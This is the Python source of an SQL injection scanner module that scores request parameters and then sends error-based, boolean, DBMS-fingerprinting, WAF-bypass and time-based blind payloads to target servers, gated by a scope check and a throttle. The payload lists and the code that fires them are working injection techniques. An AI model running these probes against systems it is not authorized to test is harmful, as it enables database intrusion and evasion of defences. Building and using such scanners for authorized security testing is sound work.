"""
Pa55ive - SQL Injection Detection Module

Three-tier detection system enhanced with swisskeyrepo SQLi cheatsheet techniques:

  Tier 1 (Passive)    – parameter scoring: numeric, high-value names, reflected,
                        JSON body, path-segment IDs. No requests sent.

  Tier 2 (Error-based)– four detection phases per parameter:
                          A. Error-triggering chars (single quote, Unicode, encoded,
                             merging chars, WAF bypass variants)
                          B. Boolean-based (TRUE vs FALSE response comparison)
                          C. DBMS keyword identification probes
                          D. WAF bypass variants (tab/LF/comment whitespace,
                             mixed-case keywords, parenthesis grouping)

  Tier 3 (Time-based) – blind timing payloads; must be manually enabled.
                         DB-specific payloads used when DBMS is already known.

All active tiers are scope-gated and run through the shared throttle.
"""

import json
import re
import time
from datetime import datetime, timezone

import httpx
import state
from modules import throttle
from ws.manager import manager


# ---------------------------------------------------------------------------
# DB error signatures  (error-based detection + DBMS identification)
# ---------------------------------------------------------------------------

DB_ERRORS: dict[str, re.Pattern] = {
    "mysql": re.compile(
        r"you have an error in your sql syntax|warning: mysql|mysql_fetch|"
        r"mysqli_|supplied argument is not a valid mysql|"
        r"com\.mysql\.jdbc|org\.hibernate\.exception",
        re.I,
    ),
    "mssql": re.compile(
        r"unclosed quotation mark|microsoft ole db|sqlserver|"
        r"odbc sql server|incorrect syntax near|sql server.*error|"
        r"conversion of the \w+ value.*data type|"
        r"the conversion of varchar|mssql_query|sqlsrv_",
        re.I,
    ),
    "postgresql": re.compile(
        r"psqlexception|unterminated quoted string|pg_query|"
        r"postgresql error|column .* does not exist|"
        r"syntax error at or near|ERROR: invalid input syntax",
        re.I,
    ),
    "oracle": re.compile(
        r"ora-\d{5}|quoted string not properly terminated|"
        r"oracle error|pl/sql|from keyword not found where expected|"
        r"sql command not properly ended|ORA-\d{4}",
        re.I,
    ),
    "sqlite": re.compile(
        r"sqlite3::|unrecognized token|sqlite_error|"
        r"no such table|near .* syntax error|sqlite.*exception",
        re.I,
    ),
}


# ---------------------------------------------------------------------------
# Tier 1 – high-value parameter name patterns
# ---------------------------------------------------------------------------

_HI_VALUE_RE = re.compile(
    r"^("
    # Identifier params (classic injection targets)
    r"id|uid|user_?id|prod.*id|item.*id|order.*id|cat_?id|cid|pid|nid|eid|"
    r"page_?id|post_?id|article_?id|news_?id|msg_?id|message_?id|record_?id|"
    r"doc_?id|report_?id|session_?id|ref_?id|parent_?id|group_?id|"
    # Sorting / ordering (often string-interpolated directly into SQL ORDER BY)
    r"sort|order|orderby|sortby|order_?by|sort_?by|sort_?field|order_?field|"
    r"col|column|direction|dir|asc|desc|"
    # Search / filter (often reflected into WHERE clause)
    r"search|query|q|keyword|filter|term|s|find|lookup|"
    # Auth / user params
    r"user|username|login|email|name|pass|password|passwd|pwd|uname|account|"
    # File / include (often path traversal + LFI, but also SQLi context)
    r"file|path|page|view|template|include|document|lang|locale|"
    # Action / module routing (sometimes used in WHERE clauses)
    r"action|module|func|function|type|mode|category|section|"
    # Value params
    r"val|value|data|input|field|param|arg|var|"
    r"from|to|start|end|begin|limit|offset|count|num|number"
    r")$",
    re.I,
)


# ---------------------------------------------------------------------------
# Tier 2 – entry point detection payload sets
# ---------------------------------------------------------------------------

# Phase A: error-triggering chars (string context)
_STRING_ERR_PAYLOADS: list[str] = [
    "'",                     # classic single quote
    '"',                     # double quote
    "\\",                    # backslash
    ";",                     # statement terminator
    "*",                     # wildcard
    "')",                    # quote + close paren
    "'))",                   # quote + double close paren
    "'--",                   # quote + line comment
    "'-- -",                 # MySQL-style comment
    "\u02BA",                # MODIFIER LETTER DOUBLE PRIME → " on many WAFs
    "\u02B9",                # MODIFIER LETTER PRIME → ' on many WAFs
    "'+''",                  # string concatenation (merging char)
    "'||''",                 # pipe concatenation
    "' '",                   # space merging
    "'+'FUZZ",               # concat merging with literal
    "'||'FUZZ",              # pipe merging with literal
    "%27",                   # URL-encoded ' (double-decode test)
    "%%2727",                # double-encoded ' (double-decode test)
    "%2527",                 # another double-encode variant
]

# Phase A: error-triggering (numeric/integer context)
_NUMERIC_ERR_PAYLOADS: list[str] = [
    "1'",                    # append quote to integer
    "0'",
    "1\"",                   # double quote after numeric
    "1\\",                   # backslash after numeric
    "1;",                    # stacked query attempt
    "1`",                    # backtick (MySQL identifier escape)
]

# Phase B: boolean detection payloads (string context)
# Paired: [0]=TRUE, [1]=FALSE
_STRING_BOOL_PAIRS: list[tuple[str, str]] = [
    ("' OR '1'='1'-- -",   "' AND '1'='2'-- -"),
    ("' AND 1=1-- -",      "' AND 1=2-- -"),
    ("' OR 1=1-- -",       "' OR 1=2-- -"),
]

# Phase B: boolean detection payloads (numeric context)
_NUMERIC_BOOL_PAIRS: list[tuple[str, str]] = [
    ("1 AND 1=1-- -",      "1 AND 1=2-- -"),
    ("1 OR 1=1-- -",       "1 OR 1=2-- -"),
    ("-1 OR 1=1-- -",      "-1 OR 1=2-- -"),
]

# Phase C: DBMS keyword probes – appended to confirmed injection point
# Format for string context:  {orig}' AND {expr}-- -
# Format for numeric context: {orig} AND {expr}-- -
DBMS_ID_PROBES: dict[str, list[str]] = {
    "mysql": [
        "conv('a',16,2)=conv('a',16,2)",
        "connection_id()=connection_id()",
        "crc32('MySQL')=crc32('MySQL')",
    ],
    "mssql": [
        "@@CONNECTIONS>0",
        "@@CPU_BUSY=@@CPU_BUSY",
        "USER_ID(1)=USER_ID(1)",
    ],
    "postgresql": [
        "5::int=5",
        "pg_client_encoding()=pg_client_encoding()",
        "current_database()=current_database()",
    ],
    "oracle": [
        "ROWNUM=ROWNUM",
        "RAWTOHEX('AB')=RAWTOHEX('AB')",
        "LNNVL(0=123)",
    ],
    "sqlite": [
        "sqlite_version()=sqlite_version()",
        "last_insert_rowid()=last_insert_rowid()",
    ],
}

# Phase D: WAF bypass variants – alternative whitespace + comment injection
_WAF_BYPASS_PAYLOADS: list[str] = [
    "'\t OR\t 1=1-- -",          # literal tab as whitespace
    "'\nOR\n1=1-- -",            # LF as whitespace
    "'/**/OR/**/1=1-- -",        # comment-based whitespace bypass
    "' Or 1=1-- -",              # mixed case
    "' oR 1=1-- -",              # mixed case variant
    "'/*!OR*/1=1-- -",           # MySQL conditional comment
    "' AND(1)=(1)-- -",          # parenthesis grouping (no spaces around =)
    "' AND/**/1=1-- -",          # comment between keyword and condition
    "' OR%091=1-- -",            # URL-encoded tab in value
    "' OR%0a1=1-- -",            # URL-encoded LF in value
]


# ---------------------------------------------------------------------------
# Tier 3 – time-based blind payloads (db-specific)
# ---------------------------------------------------------------------------

TIER3_PAYLOADS: dict[str, list[str]] = {
    "mysql": [
        "' AND SLEEP(5)-- -",
        "1 AND SLEEP(5)-- -",
        "' AND '1'='1' AND SLEEP(5)-- -",
        "' AND BENCHMARK(5000000,MD5(1))-- -",
    ],
    "mssql": [
        "'; WAITFOR DELAY '0:0:5'-- -",
        "1; WAITFOR DELAY '0:0:5'-- -",
        "' IF(1=1) WAITFOR DELAY '0:0:5'-- -",
    ],
    "postgresql": [
        "'; SELECT pg_sleep(5)-- -",
        "1; SELECT pg_sleep(5)-- -",
        "' AND 1=(SELECT 1 FROM pg_sleep(5))-- -",
    ],
    "oracle": [
        "' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)-- -",
        "' OR 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)-- -",
    ],
    "sqlite": [
        "' AND 1=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(500000000/2))))-- -",
    ],
    "generic": [
        "' AND SLEEP(5)-- -",
        "1 AND SLEEP(5)-- -",
        "'; WAITFOR DELAY '0:0:5'-- -",
        "'; SELECT pg_sleep(5)-- -",
        "' AND '1'='1' AND SLEEP(5)-- -",
    ],
}

SLEEP_SECONDS    = 5
TIMING_THRESHOLD = SLEEP_SECONDS + 2


# ---------------------------------------------------------------------------
# Scan-request recording helper
# ---------------------------------------------------------------------------

async def _record_probe(
    traffic_id: str, module: str, method: str, url: str,
    param: str, payload: str,
    status: int | None, elapsed_ms: int | None, response_body: str,
) -> None:
    rec = {
        "id":               state.new_id(),
        "traffic_id":       traffic_id,
        "module":           module,
        "method":           method.upper(),
        "url":              url,
        "param":            param,
        "payload":          payload,
        "status":           status,
        "response_ms":      elapsed_ms,
        "response_snippet": response_body[:300],
        "timestamp":        datetime.now(timezone.utc).isoformat(),
    }
    state.scan_requests.insert(0, rec)
    if len(state.scan_requests) > state.MAX_SCAN_REQS:
        del state.scan_requests[state.MAX_SCAN_REQS:]
    await manager.broadcast("scan_request", {"item": rec})


# ---------------------------------------------------------------------------
# HTTP helper (throttled)
# ---------------------------------------------------------------------------

async def _fire(
    client: httpx.AsyncClient,
    method: str,
    base_url: str,
    headers: dict,
    params: dict,
) -> httpx.Response | None:
    """Fire one throttled request; returns response or None on error."""
    try:
        if method == "GET":
            return await throttle.request(client, "get", base_url,
                                          params=params, headers=headers)
        else:
            return await throttle.request(client, "post", base_url,
                                          data=params, headers=headers)
    except Exception:
        return None


def _similar(a: str, a_status: int | None, b: str, b_status: int | None) -> bool:
    """True if two responses are likely from the same code-path."""
    if a_status != b_status:
        return False
    la, lb = len(a), len(b)
    mx = max(la, lb, 1)
    return abs(la - lb) / mx < 0.05   # within 5% length


# ---------------------------------------------------------------------------
# Tier 1 – passive parameter flagging (no requests)
# ---------------------------------------------------------------------------

def _parse_params(url: str, body: str, content_type: str = "") -> dict[str, str]:
    """
    Extract parameter name→value pairs from:
      • URL query string
      • form-encoded body (application/x-www-form-urlencoded)
      • JSON body (application/json) – top-level string/number keys only
    """
    params: dict[str, str] = {}
    # URL query string
    qs = url.split("?", 1)[1] if "?" in url else ""
    for source in (qs, body if "json" not in content_type.lower() else ""):
        for part in source.split("&"):
            if "=" not in part:
                continue
            k, _, v = part.partition("=")
            if k:
                params[k.strip()] = v.strip()
    # JSON body
    ct = content_type.lower()
    if body and ("application/json" in ct or (body.lstrip().startswith("{") and body.rstrip().endswith("}"))):
        try:
            data = json.loads(body)
            if isinstance(data, dict):
                for k, v in data.items():
                    if isinstance(v, (str, int, float)) and not isinstance(v, bool):
                        params[str(k)] = str(v)
        except Exception:
            pass
    return params


def tier1_flag(entry: dict) -> list[str]:
    """
    Return parameter names worth testing, highest priority first.

    Scoring:
      +3  high-value parameter name (id, sort, search, auth, etc.)
      +2  numeric value (classic integer injection target)
      +1  value reflected verbatim in response body
      +1  value length ≥ 2 (short strings less interesting)

    Any param with score > 0 is included.
    """
    ct     = next((v for k, v in entry.get("request_headers", {}).items()
                   if k.lower() == "content-type"), "")
    params = _parse_params(entry.get("url", ""), entry.get("request_body", ""), ct)
    body   = entry.get("response_body", "")

    scores: dict[str, int] = {}
    for name, value in params.items():
        score = 0
        if _HI_VALUE_RE.match(name):
            score += 3
        if re.fullmatch(r"\d+", value):
            score += 2
        elif len(value) >= 2 and value in body:
            score += 1
        if score > 0:
            scores[name] = score

    return sorted(scores, key=lambda n: scores[n], reverse=True)


# ---------------------------------------------------------------------------
# Tier 2 – active testing (error, boolean, DBMS ID, WAF bypass)
# ---------------------------------------------------------------------------

async def tier2_test(entry: dict, params: list[str]) -> list[dict]:
    """
    Run entry-point detection against each parameter in four phases.
    Returns a list of SQLi result dicts (may include multiple per param).
    """
    results: list[dict] = []
    base_url  = entry["url"].split("?")[0]
    method    = entry["method"].upper()
    ct        = next((v for k, v in entry.get("request_headers", {}).items()
                      if k.lower() == "content-type"), "")
    headers   = {k: v for k, v in entry.get("request_headers", {}).items()
                 if k.lower() not in ("content-length", "host")}
    orig_params = _parse_params(entry["url"], entry.get("request_body", ""), ct)

    async with httpx.AsyncClient(timeout=20, follow_redirects=True,
                                  verify=False) as client:
        for param in params:
            orig_val   = orig_params.get(param, "1")
            is_numeric = bool(re.fullmatch(r"\d+", orig_val))

            confirmed_db: str | None = None   # set once injection is confirmed
            confirmed    = False

            # ── Phase A: error-triggering chars ───────────────────────────────
            err_payloads = (
                _NUMERIC_ERR_PAYLOADS if is_numeric else _STRING_ERR_PAYLOADS
            )
            for payload in err_payloads:
                test_p = {**orig_params, param: payload}
                t0     = time.monotonic()
                resp   = await _fire(client, method, base_url, headers, test_p)
                if resp is None:
                    continue
                elapsed_ms = round((time.monotonic() - t0) * 1000)
                await _record_probe(entry["id"], "sqli", method, str(resp.url),
                                    param, payload, resp.status_code,
                                    elapsed_ms, resp.text)
                for db_type, pattern in DB_ERRORS.items():
                    if pattern.search(resp.text):
                        confirmed_db = db_type
                        confirmed    = True
                        results.append({
                            "id":          state.new_id(),
                            "traffic_id":  entry["id"],
                            "tier":        2,
                            "param":       param,
                            "payload":     payload,
                            "db_type":     db_type,
                            "status":      resp.status_code,
                            "confidence":  "high",
                            "response_ms": elapsed_ms,
                        })
                        break
                if confirmed:
                    break   # found via error – skip to DBMS ID

            # ── Phase B: boolean detection ────────────────────────────────────
            if not confirmed:
                bool_pairs = (
                    _NUMERIC_BOOL_PAIRS if is_numeric else _STRING_BOOL_PAIRS
                )
                # Baseline
                base_resp = await _fire(client, method, base_url, headers, orig_params)
                for true_pay, false_pay in bool_pairs:
                    true_resp  = await _fire(client, method, base_url, headers,
                                             {**orig_params, param: true_pay})
                    false_resp = await _fire(client, method, base_url, headers,
                                             {**orig_params, param: false_pay})
                    if not (base_resp and true_resp and false_resp):
                        continue

                    # Record the pair probes
                    for pay, resp in [(true_pay, true_resp), (false_pay, false_resp)]:
                        await _record_probe(entry["id"], "sqli", method, str(resp.url),
                                            param, pay, resp.status_code, None, resp.text)

                    true_like_base  = _similar(true_resp.text,  true_resp.status_code,
                                               base_resp.text,  base_resp.status_code)
                    false_like_base = _similar(false_resp.text, false_resp.status_code,
                                               base_resp.text,  base_resp.status_code)

                    if true_like_base and not false_like_base:
                        confirmed = True
                        results.append({
                            "id":          state.new_id(),
                            "traffic_id":  entry["id"],
                            "tier":        2,
                            "param":       param,
                            "payload":     true_pay,
                            "db_type":     None,   # refined in phase C
                            "status":      true_resp.status_code,
                            "confidence":  "medium",
                            "response_ms": None,
                        })
                        break

            # ── Phase C: DBMS keyword identification ──────────────────────────
            if confirmed and not confirmed_db:
                # Get a "true" baseline to compare probes against
                true_pay   = ("1 AND 1=1-- -" if is_numeric
                               else "' AND 1=1-- -")
                true_base  = await _fire(client, method, base_url, headers,
                                         {**orig_params, param: true_pay})
                if true_base:
                    for db_type, probe_exprs in DBMS_ID_PROBES.items():
                        for expr in probe_exprs:
                            if is_numeric:
                                probe_val = f"{orig_val} AND {expr}-- -"
                            else:
                                probe_val = f"{orig_val}' AND {expr}-- -"
                            probe_resp = await _fire(client, method, base_url,
                                                     headers,
                                                     {**orig_params, param: probe_val})
                            if probe_resp and _similar(probe_resp.text,
                                                        probe_resp.status_code,
                                                        true_base.text,
                                                        true_base.status_code):
                                confirmed_db = db_type
                                # Update the boolean result with the identified db
                                for r in results:
                                    if r["param"] == param and r["db_type"] is None:
                                        r["db_type"]    = db_type
                                        r["confidence"] = "high"
                                break
                        if confirmed_db:
                            break

            # ── Phase D: WAF bypass (only if phases A–C all failed) ───────────
            if not confirmed:
                for payload in _WAF_BYPASS_PAYLOADS:
                    test_p = {**orig_params, param: payload}
                    t0     = time.monotonic()
                    resp   = await _fire(client, method, base_url, headers, test_p)
                    if resp is None:
                        continue
                    elapsed_ms = round((time.monotonic() - t0) * 1000)
                    await _record_probe(entry["id"], "sqli", method, str(resp.url),
                                        param, f"WAF-bypass: {payload}",
                                        resp.status_code, elapsed_ms, resp.text)
                    for db_type, pattern in DB_ERRORS.items():
                        if pattern.search(resp.text):
                            results.append({
                                "id":          state.new_id(),
                                "traffic_id":  entry["id"],
                                "tier":        2,
                                "param":       param,
                                "payload":     payload,
                                "db_type":     db_type,
                                "status":      resp.status_code,
                                "confidence":  "medium",
                                "response_ms": elapsed_ms,
                            })
                            confirmed = True
                            break
                    if confirmed:
                        break

    return results


# ---------------------------------------------------------------------------
# Tier 3 – time-based blind testing
# ---------------------------------------------------------------------------

async def tier3_test(
    entry: dict, params: list[str], db_hint: str | None = None
) -> list[dict]:
    """
    Send timing payloads and measure elapsed time.
    Only runs when state.modules['sqli_tier3'] is True.
    Uses db_hint (identified DBMS) to focus payloads when available.
    """
    results: list[dict] = []
    base_url  = entry["url"].split("?")[0]
    method    = entry["method"].upper()
    ct        = next((v for k, v in entry.get("request_headers", {}).items()
                      if k.lower() == "content-type"), "")
    headers   = {k: v for k, v in entry.get("request_headers", {}).items()
                 if k.lower() not in ("content-length", "host")}
    orig_params = _parse_params(entry["url"], entry.get("request_body", ""), ct)

    if db_hint and db_hint in TIER3_PAYLOADS:
        payload_map = {db_hint: TIER3_PAYLOADS[db_hint]}
    else:
        payload_map = TIER3_PAYLOADS

    async with httpx.AsyncClient(
        timeout=SLEEP_SECONDS + 10, follow_redirects=True, verify=False
    ) as client:
        for param in params:
            for db_type, payloads in payload_map.items():
                for payload in payloads:
                    test_p = {**orig_params, param: payload}
                    try:
                        start = time.monotonic()
                        if method == "GET":
                            resp = await throttle.request(client, "get", base_url,
                                                          params=test_p, headers=headers)
                        else:
                            resp = await throttle.request(client, "post", base_url,
                                                          data=test_p, headers=headers)
                        elapsed    = time.monotonic() - start
                        elapsed_ms = round(elapsed * 1000)

                        await _record_probe(entry["id"], "sqli-t3", method,
                                            str(resp.url), param, payload,
                                            resp.status_code, elapsed_ms, resp.text)

                        if elapsed >= TIMING_THRESHOLD:
                            results.append({
                                "id":          state.new_id(),
                                "traffic_id":  entry["id"],
                                "tier":        3,
                                "param":       param,
                                "payload":     payload,
                                "db_type":     db_type if db_type != "generic" else None,
                                "status":      resp.status_code,
                                "confidence":  "medium",
                                "response_ms": elapsed_ms,
                            })
                    except Exception:
                        pass

    return results


# ---------------------------------------------------------------------------
# Orchestrator – called by the SQLi router
# ---------------------------------------------------------------------------

async def run_sqli_scan(entry: dict) -> list[dict]:
    """
    Run all enabled tiers against a traffic entry.
    Returns combined results from all tiers.
    """
    if not state.is_in_scope(entry.get("host", "")):
        return []

    results: list[dict] = []

    # Tier 1 – parameter scoring (no requests)
    params = tier1_flag(entry)
    if not params:
        return []

    # Tag tier-1 candidates so the UI can see them before active probing
    for p in params:
        results.append({
            "id":          state.new_id(),
            "traffic_id":  entry["id"],
            "tier":        1,
            "param":       p,
            "payload":     None,
            "db_type":     None,
            "status":      None,
            "confidence":  "low",
            "response_ms": None,
        })

    # Tier 2 – error-based + boolean + DBMS ID + WAF bypass
    tier2 = await tier2_test(entry, params)
    results.extend(tier2)

    # Tier 3 – timing blind (only if manually enabled, and tier2 found nothing)
    # Use DBMS hint from tier2 to focus payloads when available
    if state.modules.get("sqli_tier3") and not tier2:
        db_hint = None
        tier3   = await tier3_test(entry, params, db_hint)
        results.extend(tier3)

    return results
